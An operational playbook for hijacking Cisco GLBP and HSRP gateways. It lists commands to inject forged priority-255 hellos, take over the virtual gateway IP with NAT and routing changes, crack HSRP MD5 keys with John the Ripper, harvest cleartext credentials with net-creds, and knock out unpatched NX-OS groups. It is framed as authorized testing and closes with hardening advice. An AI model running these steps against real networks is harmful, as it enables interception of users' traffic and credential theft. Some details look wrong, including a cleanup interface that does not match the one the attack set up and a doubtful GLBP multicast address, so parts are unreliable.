# FHRP (GLBP / HSRP) Hijack Field Playbook

Operational procedure for authorized assessments of Cisco first-hop redundancy protocols. All actions assume you already hold written authorization, on-link L2 access to the victim segment, and a test window agreed with the network owner.

---

## Protocol Reference

| Property | GLBP | HSRPv1 | HSRPv2 (IPv4) | HSRPv2 (IPv6) |
|---|---|---|---|---|
| Transport | UDP/3222 | UDP/1985 | UDP/1985 | UDP/2029 |
| Multicast / group addr | 224.0.0.22 (IPv4), FF02::66 (IPv6) | 224.0.0.2 | 224.0.0.102 | FF02::66 |
| Virtual MAC | `0007.b4xx.xxyy` (xx=group, yy=AVF) | `0000.0c07.acXX` | `0000.0c9f.fXXX` | `0005.73a0.0000`–`0005.73a0.0fff` |
| Default hello / hold | 3 s / 10 s | 3 s / 10 s | 3 s / 10 s | 3 s / 10 s |
| Election model | AVG (leader) + AVF (forwarders); load-balanced | Single Active, others Standby | Single Active | Single Active |
| Priority range | 1–255, default 100 | 0–255, default 100 | 0–255, default 100 | 0–255, default 100 |
| Authentication | none (plaintext-type group auth only) | plaintext or MD5 | MD5 (type-1/2 TLV) | MD5 (type-1/2 TLV) |

Timers are configurable — confirm actual values from captured hellos rather than assuming defaults.

---

## Recon: Detect FHRP Traffic

**When to use:** Always, before any injection — you need the virtual IP, group number, protocol version, auth state, and current peer priorities.

1. Capture hellos on the target segment. Filter on the protocol ports.

```
sudo tcpdump -i eth0 -nn -e 'udp port 3222 or udp port 1985 or udp port 2029' -w fhrp_traffic.pcap
```

2. Read from the capture: source addresses of AVG/Active and Standby peers, group number, advertised priority, virtual MAC, virtual IP, auth type and auth string.
3. Confirm the virtual gateway IP hosts a live ARP entry and that hosts use it as their default gateway:

```
ip neigh show dev eth0
arp -n
```

4. Determine whether preemption is enabled on the Active/AVG. If preemption is off (GLBP default), priority alone will not displace the leader — you need the DoS or forced-transition path instead.
5. Identify authentication mode: absence of an auth TLV/string = none; fixed-length ASCII string = plaintext; 16/32-byte digest = MD5.

---

## GLBP Hijack via Priority Injection

**When to use:** Target runs GLBP (UDP/3222), no effective authentication, and you can inject raw packets on the segment. A higher priority alone only wins if **gateway preemption is enabled on the AVG** (disabled by default on Cisco) — otherwise this degrades to a forwarding/ARP disruption/DoS unless the AVG can be forced to yield.

**Preconditions:** on-link L2 access to the GLBP group; GLBP group not using a configured authentication string that rejects you; ability to emit crafted UDP/3222 packets (protocol-aware tool, e.g. Loki's GLBP module).

1. Gather virtual IP, group number, current AVG priority, and auth state from the capture.
2. Enable promiscuous mode and IP forwarding on the attacker interface.

```
sudo ip link set eth0 promisc on
sudo sysctl -w net.ipv4.ip_forward=1
```

3. Identify the target AVG router IP and generate a gratuitous ARP so hosts resolve the virtual MAC to the attacker.
4. Inject a crafted GLBP packet impersonating the AVG with priority 255 and weight 255, matching the observed group number, virtual IP, hello/hold timers, and auth state.
5. Claim the AVG role. If the target does not yield (preemption disabled), confirm whether the Active is being suppressed — a standing DoS, not a takeover.
6. Assign a secondary address on the attacker interface mirroring the GLBP virtual IP.

```
sudo ifconfig eth0:1 10.10.100.254 netmask 255.255.255.0
```

7. Add SNAT so all transit traffic is visible and return traffic resolves.

```
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

8. Restore upstream reachability through the legitimate AVG so the segment does not black-hole.

```
sudo route del default
sudo route add -net 0.0.0.0 netmask 0.0.0.0 gw 10.10.100.100
```

9. Validate the position: hosts should now ARP for the virtual MAC and have frames delivered to the attacker interface.

---

## HSRP Hijack via Forged Hello / Coup

**When to use:** Target runs HSRP (UDP/1985 v1/v2, UDP/2029 v2-IPv6) with no effective authentication, and you can inject crafted packets matching the negotiated version.

**Preconditions:** match the negotiated version exactly (v1 vs v2 — v2 uses TLVs); capture an authentic hello first so group state, priority, timers, auth data, and virtual IP are reproduced correctly. Preemption must be configured on the Active for a priority-255 peer to take over; without it the forged hellos still force the Active out of service (DoS).

1. Capture a genuine hello and decode: version, group, virtual IP, virtual MAC, priority, timers, auth type, auth value.
2. Enable promiscuous mode and IP forwarding.

```
sudo ip link set eth0 promisc on
sudo sysctl -w net.ipv4.ip_forward=1
```

3. Use a protocol-aware injector (e.g. Loki's HSRP / HSRPv2 module) to locate the advertisements, then target the specific router, supply the plaintext or cracked MD5 key, and send a forged Hello (or Coup) advertising priority 255 in the target's group.
4. Confirm the Active's state transition in the capture — a real takeover shows the legitimate Active dropping to standby or ceasing hellos.
5. Assign the virtual gateway IP as a secondary address on the attacker interface.

```
sudo ifconfig eth0:1 10.10.100.254 netmask 255.255.255.0
```

6. SNAT outbound transit traffic.

```
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

7. Point the default route at the former Active so upstream traffic still flows while downstream traffic lands on the attacker.

```
sudo route del default
sudo route add -net 0.0.0.0 netmask 0.0.0.0 gw 10.10.100.100
```

8. Verify by watching ARP for the virtual MAC resolve to the attacker and hosts' default-gateway traffic traversing the interface.

---

## Cracking HSRP MD5 Authentication

**When to use:** The capture shows MD5-type authentication (type 1 or 2, TLV-based in HSRPv2) and you need the key to inject valid hellos that the Active will accept.

**Preconditions:** `hsrp2john.py` from the John the Ripper suite (script is Python 2 only); a wordlist with plausible keys (SNMP community strings, site passwords).

1. Save HSRP-bearing traffic to a pcap.

```
tcpdump -w hsrp_traffic.pcap
```

2. Extract the MD5 digests.

```
python2 hsrp2john.py hsrp_traffic.pcap > hsrp_hashes
```

3. Crack the digests.

```
john --wordlist=mywordlist.txt hsrp_hashes
```

4. Test each recovered key against the live group by injecting a hello signed with it; a state change on the Active confirms validity.

---

## Replay and Forge with Plaintext Authentication

**When to use:** The capture shows plaintext (type 1 / ASCII) authentication.

1. Extract the auth string from the pcap — plaintext keys are carried inside the packet.
2. Reuse the string verbatim in the forged Hello/Coup; there is no key derivation to defeat.
3. Note that a passive on-link observer sees HSRP multicast on UDP/1985/2029 and can always capture the key.

---

## Post-Hijack Traffic Capture

**When to use:** Immediately after a successful GLBP/HSRP takeover, to confirm the position and collect cleartext credentials from the transit path.

**Preconditions:** attacker interface already holds the virtual gateway IP; SNAT and routing configured; `net-creds.py` (Python 2) on the attacker host.

1. Start the credential sniffer on the attacker interface.

```
sudo python2 net-creds.py -i eth0
```

2. Trigger traffic on the victim segment (user logins, HTTP, FTP, SMTP, Telnet, POP3/IMAP) so the attacker sees plaintext sessions.
3. Triage findings: credentials, tokens, session cookies, internal hostnames and IP ranges.

---

## Platform-Specific Unauthenticated DoS (NX-OS)

**When to use:** Target is Cisco NX-OS and you want to prove that malformed packets bypass HSRP authentication and kill the redundancy group without needing any credential. This is a **DoS only** — it does not grant a gateway position.

**Preconditions:** affected NX-OS release not carrying the fix for Cisco advisory CSCup11309. Confirm the target platform and OS version before testing; on patched releases the malformed packets are rejected.

1. Identify the NX-OS platform and its patch level (unpatched required for this technique).
2. Confirm the HSRP group on the vulnerable device and the auth configuration in place.
3. Transmit malformed HSRP packets to the target's HSRP address/port to bypass authentication and force group failure.
4. Validate impact: the Active stops answering, standby election fails, and hosts lose gateway reachability.

---

## Cleanup

**When to use:** At the end of every test window.

1. Stop captures and sniffers; kill the injector sessions.
2. Remove the spoofed secondary address and NAT rule.

```
sudo ifconfig eth0:0 down
sudo iptables -t nat -D POSTROUTING -o eth0 -j MASQUERADE
```

3. Restore default routing through the legitimate gateway and reset promiscuous mode.

```
sudo route del default
sudo route add -net 0.0.0.0 netmask 0.0.0.0 gw 10.10.100.100
sudo ip link set eth0 promisc off
sudo sysctl -w net.ipv4.ip_forward=0
```

4. Confirm the redundancy group is back to a single Active, all hosts have a valid ARP entry for the virtual MAC, and gateway reachability is restored.

---

## Hardening Recommendations to Report

| Finding | Remediation |
|---|---|
| GLBP/HSRP with no authentication | Configure MD5 authentication (`authentication md5 key-chain ...`) with a strong key-chain |
| Plaintext HSRP authentication | Migrate to MD5; plaintext keys travel in the packet and are replayable |
| GLBP gateway preemption enabled / priority 255 accepted from any peer | Disable preemption or apply `glbp preempt` restrictions, and use interface ACLs on UDP/1985, 3222, 2029 |
| NX-OS below the CSCup11309 fix | Upgrade; malformed packets bypass HSRP authentication |
| FHRP multicast exposed to untrusted VLANs | Filter FHRP multicast (224.0.0.2, 224.0.0.22, 224.0.0.102, FF02::66) at the distribution/access boundary |
| Any on-link host able to install a secondary address matching the virtual IP | Enforce DHCP snooping, dynamic ARP inspection, and IP source guard on access ports |
